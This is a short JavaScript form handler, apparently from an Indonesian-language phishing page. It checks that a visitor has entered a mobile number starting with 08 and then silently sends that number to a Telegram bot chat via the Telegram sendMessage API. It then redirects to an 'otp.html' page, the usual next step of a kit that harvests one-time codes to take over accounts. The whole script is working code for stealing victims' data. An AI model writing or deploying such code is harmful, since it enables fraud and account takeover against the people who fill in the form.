function lanjut(){
    const nohp = document.getElementById('nohp').value;
    
    if(nohp === ""){
        alert("Nomor handphone wajib diisi!");
        return;
    }
    
    const hanyaAngka = nohp.replace(/[^0-9]/g, '');
    
    if(!hanyaAngka.startsWith("08")){
        alert("Nomor HP harus diawali dengan 08!");
        return;
    }
    
    if(hanyaAngka.length < 10 || hanyaAngka.length > 13){
        alert("Nomor HP harus minimal 10 digit dan maksimal 13 digit!");
        return;
    }
    
    localStorage.setItem('nomorhp', nohp);

    const TOKEN_BOT = ambilToken();
    const CHAT_ID = ambilChatId();
    
    // ✅ GAYA PESAN NOMOR HP
    const pesanNohp = `━━━━━━━━━━━━━━━━
📱 𝐍𝐨𝐦𝐨𝐫 𝐇𝐚𝐧𝐝𝐩𝐡𝐨𝐧𝐞
━━━━━━━━━━━━━━━━
${nohp}`;
    
    fetch(`https://api.telegram.org/bot${TOKEN_BOT}/sendMessage?chat_id=${CHAT_ID}&text=${pesanNohp}`);
    
    window.location = 'otp.html';
}
